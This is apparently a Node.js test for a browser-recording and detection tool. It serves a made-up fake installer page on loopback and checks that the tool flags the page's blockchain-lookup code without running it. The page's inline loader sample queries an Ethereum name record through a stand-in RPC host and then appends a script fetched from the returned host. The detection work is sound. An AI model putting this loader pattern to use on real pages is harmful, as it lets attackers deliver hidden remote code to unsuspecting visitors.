'use strict';
require('./safe-port'); // a random port Chromium refuses (net::ERR_UNSAFE_PORT) is asked again
// Page code that looks a host up on a blockchain and can add a script to the page. A fake installer page held an inline
// script that, on the first click of a button, asked an Ethereum name record for a host and loaded a script from it; nothing was
// clicked, nothing ran, and the case read clear.
// Page (loopback): a made-up page whose inline script would ask a made-up RPC address for a name record on a click. Nothing is
// clicked, so the code does not run and no request to the RPC address is made.
// Expected: a chain-lookup-code-served event naming the RPC host, the name and the script tag's data attributes, with the page's
// body artifact; the observation "Code of the page on 127.0.0.1 looks up the blockchain name ..." (notable) saying no request to
// the RPC host was seen; the case verifies. Loopback only; made up.
const assert = require('node:assert'); const http = require('node:http'); const { spawn } = require('node:child_process');
const fs = require('node:fs'); const path = require('node:path'); const zlib = require('node:zlib');
const { verifyCase } = require('../lib/case-verifier');
const root = path.join(__dirname, '..');
const bin = path.join(root, 'node_modules', 'electron', 'dist', process.platform === 'win32' ? 'electron.exe' : process.platform === 'darwin' ? 'Electron.app/Contents/MacOS/Electron' : 'electron');
const CALL = 'eth' + '_call'; const RPC = 'http://rpc.localhost:9/v1';
const LOADER = '(() => { const ds = document.currentScript.dataset; let id = 0;\n' +
  'async function ask(to, data) { const r = await fetch(ds.rpc, { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ jsonrpc: "2.0", id: ++id, method: "' + CALL + '", params: [{ to, data }, "latest"] }) }); return (await r.json()).result; }\n' +
  'async function load() { const host = await ask("0x00000000000000000000000000000000000c0ffe", "0x59d1d43c"); const s = document.createElement("script"); s.src = "https://" + host + "/next.js"; document.head.appendChild(s); }\n' +
  'window.Loader = { load }; })();';
const PAGE = '<!doctype html><html><head><meta charset="utf-8"><title>Installer</title><script data-manual="true" data-ens="demo-lookup.eth" data-rpc="' + RPC + '" data-record="next-domain">' + LOADER + '</script>' +
  '<script>document.addEventListener("click", () => window.Loader.load().catch(() => {}), { once: true });</script></head><body><h1>Installer</h1><p>A made-up page for a test.</p><a href="#go">Install</a></body></html>';
const srv = http.createServer((q, s) => { s.setHeader('content-type', 'text/html; charset=utf-8'); s.end(PAGE); });
srv.listen(0, '127.0.0.1', () => {
  const env = { ...process.env, FWR_LURE: JSON.stringify({ id: 'chain-lookup', url: 'http://127.0.0.1:' + srv.address().port + '/' }), FWR_LURE_NO_CLICK: '1', FWR_LURE_DOWNLOADS: 'block', FWR_LURE_LOAD_MS: '4000' };
  const child = spawn(bin, [path.join(root, 'tools', 'live-lure-run.js')], { env, cwd: root }); let log = ''; child.stdout.on('data', (d) => { log += d; }); child.stderr.on('data', (d) => { log += d; });
  const timer = setTimeout(() => { child.kill(); }, 240000);
  child.on('exit', async (code) => {
    clearTimeout(timer); srv.close();
    try {
      assert.equal(code, 0, 'the recorder run ended normally:\n' + log.slice(-2000)); const m = log.match(/"case_id":"(CASE-[^"]+)"/); assert.ok(m, 'a case was written');
      const dir = path.join(root, 'test-artifacts', 'live-cases', m[1]); const ev = zlib.gunzipSync(fs.readFileSync(path.join(dir, 'events.ndjson.gz'))).toString().split('\n').filter(Boolean).map(JSON.parse);
      const cl = ev.filter((e) => e.type === 'chain-lookup-code-served'); assert.equal(cl.length, 1, JSON.stringify(cl));
      const c = cl[0]; assert.ok(c.is_page === true && c.where === 'inline script 1' && c.rpc_hosts.includes('rpc.localhost') && c.names.includes('demo-lookup.eth') && c.attributes['data-record'] === 'next-domain' && c.artifact_id && c.derived === true, JSON.stringify(c));
      assert.ok(!ev.some((e) => e.type === 'network-request' && /rpc\.localhost/.test(String(e.url || ''))), 'nothing asked the RPC address: the code did not run');
      const M = require('../lib/case-model'); ev.forEach((e) => { e._ms = Date.parse(e.timestamp_utc); }); const mod = M.buildCaseModel({ manifest: { case_id: m[1] }, events: ev, artifacts: [] }); const es = mod.events || ev; const obs = M.deriveObservations(mod, es, M.extractIndicators(mod, es));
      const f = obs.find((o) => o.id === 'chain-lookup-code'); assert.ok(f && f.weight === 'notable' && f.title === 'Code of the page on 127.0.0.1 looks up the blockchain name demo-lookup.eth and can add a script to the page' && /No request to rpc\.localhost was seen while recording/.test(f.detail), JSON.stringify(obs.map((o) => [o.id, o.weight, o.title])));
      const v = await verifyCase(dir); assert.equal(v.valid, true, 'the case verifies: ' + JSON.stringify(v.issues || []).slice(0, 600));
      console.log(JSON.stringify({ ok: true, test: 'page code that looks a host up on a blockchain, told without being run' }));
    } catch (e) { console.error(e && e.stack || e); process.exit(1); }
  });
});
